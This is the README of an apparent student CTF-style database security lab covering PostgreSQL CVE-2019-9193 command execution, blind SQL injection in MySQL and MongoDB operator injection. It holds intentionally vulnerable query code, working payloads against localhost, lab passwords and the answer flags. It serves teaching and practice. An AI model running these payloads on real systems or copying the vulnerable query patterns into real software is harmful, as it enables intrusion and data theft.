# 🛡️ DBSec Assignment 1 — Vulnerable Lab Environment

A **Dockerized CTF-style lab** containing three realistic, exploitable database vulnerabilities covering SQL injection, NoSQL injection, and a real-world CVE. Each challenge is fully self-contained and provable with a unique flag.

---

## 📋 Table of Contents

- [Overview](#overview)
- [Prerequisites](#prerequisites)
- [Quick Start](#quick-start)
- [Architecture](#architecture)
- [Vulnerabilities](#vulnerabilities)
  - [Vuln 1 — CVE-2019-9193 PostgreSQL COPY TO PROGRAM (RCE)](#vuln-1--cve-2019-9193-postgresql-copy-to-program-rce)
  - [Vuln 2 — Time-Based Blind SQL Injection (MySQL)](#vuln-2--time-based-blind-sql-injection-mysql)
  - [Vuln 3 — NoSQL Operator Injection (MongoDB)](#vuln-3--nosql-operator-injection-mongodb)
- [Flags Summary](#flags-summary)
- [Project Structure](#project-structure)

---

## Overview

This lab simulates a realistic enterprise attack surface composed of three independent vulnerable services, each targeting a different database technology and attack class:

| #   | Vulnerability                           | Database        | Type                               |
| --- | --------------------------------------- | --------------- | ---------------------------------- |
| 1   | CVE-2019-9193 — `COPY FROM PROGRAM`     | PostgreSQL 11.2 | Real CVE · RCE via privilege chain |
| 2   | Time-Based Blind SQL Injection          | MySQL 8.0       | Custom · Data exfiltration         |
| 3   | NoSQL Operator Injection (`$gt` bypass) | MongoDB 6.0     | Custom · Authentication bypass     |

---

## Prerequisites

- [Docker Desktop](https://www.docker.com/products/docker-desktop/) (v24+ recommended)
- [Docker Compose](https://docs.docker.com/compose/) (v2+ — included with Docker Desktop)
- Python 3.8+ (only needed to run the solve scripts locally)
- Python packages for solve scripts: `pip install requests psycopg2-binary`

---

## Quick Start

```bash
# 1. Clone / unzip the repository
cd assignment1-vuln-lab

# 2. Spin up the entire lab with a single command
docker compose up --build -d

# 3. Verify all containers are running
docker compose ps
```

All services will be available within ~30 seconds.

> **Tip:** Run `docker compose down -v` to tear everything down cleanly.

---

## Architecture

```
┌─────────────────────────────────────────────────────────────┐
│                     Host Machine                            │
│                                                             │
│  ┌─────────────────────┐   ┌─────────────────────────────┐ │
│  │      ctf_net        │   │         nosql_net           │ │
│  │  (bridge network)   │   │      (bridge network)       │ │
│  │                     │   │                             │ │
│  │  ┌───────────────┐  │   │  ┌──────────────────────┐  │ │
│  │  │ vuln1_postgres│  │   │  │     mongodb_db        │  │ │
│  │  │ PostgreSQL 11 │  │   │  │     MongoDB 6.0       │  │ │
│  │  │  port: 5432   │  │   │  │     port: 27017       │  │ │
│  │  └───────────────┘  │   │  └──────────┬───────────┘  │ │
│  │                     │   │             │               │ │
│  │  ┌───────────────┐  │   │  ┌──────────▼───────────┐  │ │
│  │  │  vuln2_app    │  │   │  │      nosql_app        │  │ │
│  │  │ Flask + MySQL │  │   │  │   Flask + PyMongo     │  │ │
│  │  │  port: 5000   │  │   │  │      port: 5001       │  │ │
│  │  └──────┬────────┘  │   │  └──────────────────────┘  │ │
│  │         │           │   └─────────────────────────────┘ │
│  │  ┌──────▼────────┐  │                                   │
│  │  │   vuln2_db    │  │                                   │
│  │  │   MySQL 8.0   │  │                                   │
│  │  │  (internal)   │  │                                   │
│  │  └───────────────┘  │                                   │
│  └─────────────────────┘                                   │
└─────────────────────────────────────────────────────────────┘

Exposed ports (host):
  • 5432  →  vuln1 PostgreSQL
  • 5000  →  vuln2 Flask web app
  • 5001  →  vuln3 Flask web app / API
  • 27017 →  vuln3 MongoDB
```

---

## Vulnerabilities

---

### Vuln 1 — CVE-2019-9193: PostgreSQL COPY TO PROGRAM (RCE)

| Property         | Detail                                                 |
| ---------------- | ------------------------------------------------------ |
| **CVE**          | CVE-2019-9193                                          |
| **Database**     | PostgreSQL 11.2                                        |
| **Host Port**    | `5432`                                                 |
| **Container**    | `dbsec_vuln1_cve`                                      |
| **Attack Chain** | Information Disclosure → Privilege Escalation → OS RCE |

#### What's the bug?

PostgreSQL versions prior to 11.5 allow users granted the `pg_execute_server_program` role to use the `COPY FROM PROGRAM` SQL command to execute arbitrary OS-level shell commands as the `postgres` system user.

This scenario chains **two weaknesses**:

1. **Information Disclosure** — A low-privileged `app_guest` user can read the `server_logs` table, which contains hardcoded credentials for the `db_backup_svc` account (left there by a careless developer).
2. **CVE-2019-9193** — The `db_backup_svc` account holds the `pg_execute_server_program` role, enabling OS command execution via `COPY FROM PROGRAM`.

#### Credentials Involved

| User            | Password          | Role                            |
| --------------- | ----------------- | ------------------------------- |
| `app_guest`     | `guest123`        | Low privilege — SELECT only     |
| `db_backup_svc` | `B@ckup_Svc_99X!` | Has `pg_execute_server_program` |

> The `db_backup_svc` password is leaked in plain text inside the `server_logs` table.

#### Manual Exploitation Steps

```bash
# Step 1: Connect as the low-privilege guest
docker exec -it dbsec_vuln1_cve psql -U app_guest -d erp_prod -W
# Password: guest123

# Step 2: Dump the server logs to find leaked credentials
SELECT * FROM server_logs;
# Row 3 reveals: db_backup_svc / B@ckup_Svc_99X!

# Step 3: Re-connect with the elevated account
\q
docker exec -it dbsec_vuln1_cve psql -U db_backup_svc -d erp_prod -W
# Password: B@ckup_Svc_99X!

# Step 4: Execute CVE-2019-9193 payload
CREATE TABLE cmd_exec(cmd_output text);
COPY cmd_exec FROM PROGRAM 'cat /tmp/flag.txt';
SELECT * FROM cmd_exec;
```

#### Automated Solve

```bash
cd vuln1/solve
pip install psycopg2-binary
python exploit.py
```

---

### Vuln 2 — Time-Based Blind SQL Injection (MySQL)

| Property           | Detail                                     |
| ------------------ | ------------------------------------------ |
| **Type**           | Custom — Time-Based Blind SQLi             |
| **Database**       | MySQL 8.0                                  |
| **Host Port**      | `5000`                                     |
| **Container**      | `dbsec_vuln2_app`                          |
| **Attack Surface** | `GET /search?q=` — product search endpoint |

#### What's the bug?

The Flask web application (`VulnZon Shop`) builds SQL queries by directly interpolating user input into the query string — a textbook SQL injection:

```python
# vuln2/src/app.py — Line 87
query = f"SELECT * FROM products WHERE name LIKE '%{q}%'"
```

No parameterized queries, no sanitization. Because the application suppresses database errors (it silently catches all exceptions), this is a **blind** injection — no error messages are returned. Timing side-channels (`SLEEP()`) are used instead.

#### Manual Verification

Navigate to `http://localhost:5000` and search for:

```
Laptop%' AND SLEEP(5) AND '%'='
```

If the page takes ~5 seconds to respond, the injection point is confirmed.

#### Automated Solve

The provided script performs a two-phase boolean/time-based extraction:

1. **Phase 1** — Queries `information_schema` to discover the hidden table and column names character by character.
2. **Phase 2** — Extracts the flag value from the discovered table.

```bash
cd vuln2/solve
pip install requests
python exploit.py
```

> ⚠️ The script takes several minutes to complete due to the inherent slowness of time-based extraction (2s delay per character tested).

---

### Vuln 3 — NoSQL Operator Injection (MongoDB)

| Property           | Detail                                  |
| ------------------ | --------------------------------------- |
| **Type**           | Custom — NoSQL Operator Injection       |
| **Database**       | MongoDB 6.0                             |
| **Host Port**      | `5001` (app), `27017` (MongoDB)         |
| **Containers**     | `nosql_app`, `mongodb_db`               |
| **Attack Surface** | `POST /api/login` — JSON login endpoint |

#### What's the bug?

The Flask app passes user-supplied JSON directly into a MongoDB `find_one()` query without any type validation:

```python
# vuln3/src/app.py — Line 81
user = db.users.find_one({"username": username, "password": password})
```

If `password` is expected to be a string but an attacker sends a **MongoDB query operator object** instead (e.g. `{"$gt": ""}`), the database interprets it as a query condition rather than a literal value comparison. This completely bypasses authentication.

#### Manual Exploitation

```bash
curl -s -X POST http://localhost:5001/api/login \
  -H "Content-Type: application/json" \
  -d '{"username": "admin", "password": {"$gt": ""}}'
```

The `$gt: ""` operator means _"password greater than empty string"_ — which is always true for any non-empty password, so the admin document is returned without knowing the actual password.

#### Automated Solve

```bash
cd vuln3/solve
pip install requests
python exploit.py
```

You can also exploit it via the web UI at `http://localhost:5001` by opening the browser DevTools console and running:

```javascript
fetch("/api/login", {
  method: "POST",
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify({ username: "admin", password: { $gt: "" } }),
})
  .then((r) => r.json())
  .then(console.log);
```

---

## Flags Summary

| #   | Vulnerability                  | Flag                                          |
| --- | ------------------------------ | --------------------------------------------- |
| 1   | CVE-2019-9193 PostgreSQL RCE   | `FLAG{CVE_2019_9193_Chained_With_Log_Leak}`   |
| 2   | Time-Based Blind SQL Injection | `FLAG{VulnZ0n_B1ind_SQLi_M4st3r_L1k3}`        |
| 3   | NoSQL Operator Injection       | `FLAG{nosql_operator_bypass_successful_2026}` |

---

## Project Structure

```
assignment1-vuln-lab/
│
├── docker-compose.yml          # Spins up all 4 containers
├── README.md                   # This file
│
├── vuln1/                      # CVE-2019-9193 — PostgreSQL RCE
│   ├── Dockerfile              # PostgreSQL 11.2 (vulnerable version)
│   ├── src/
│   │   └── requirements.txt    # No Python app; notes psycopg2-binary for solve script
│   ├── init/
│   │   └── 01-init.sql         # Schema, seed data, leaked credentials in logs
│   ├── config/
│   └── solve/
│       ├── exploit.py          # Automated 2-phase kill chain exploit
│       └── WRITEUP.md          # Step-by-step manual walkthrough
│
├── vuln2/                      # Time-Based Blind SQL Injection
│   ├── Dockerfile              # Python 3.9 + Flask app
│   ├── src/
│   │   ├── app.py              # Vulnerable Flask app (VulnZon Shop)
│   │   └── requirements.txt    # Flask, PyMySQL, cryptography
│   ├── init/
│   │   └── 01-init.sql         # MySQL schema + hidden_flags table
│   ├── config/
│   └── solve/
│       ├── exploit.py          # Automated time-based blind extraction script
│       └── WRITEUP.md          # Step-by-step manual walkthrough
│
├── vuln3/                      # NoSQL Operator Injection
│   ├── Dockerfile              # Python 3.10 + Flask app
│   ├── src/
│   │   ├── app.py              # Vulnerable login portal (MongoDB backend)
│   │   └── requirements.txt
│   ├── init/
│   │   └── init-mongo.js       # MongoDB seed — admin user + flag
│   ├── config/
│   └── solve/
│       ├── exploit.py          # Single-request $gt operator bypass
│       └── WRITEUP.md          # Vulnerability analysis + explanation
│
└── report/
    └── FinalReport.pdf         # Submitted penetration testing report
```
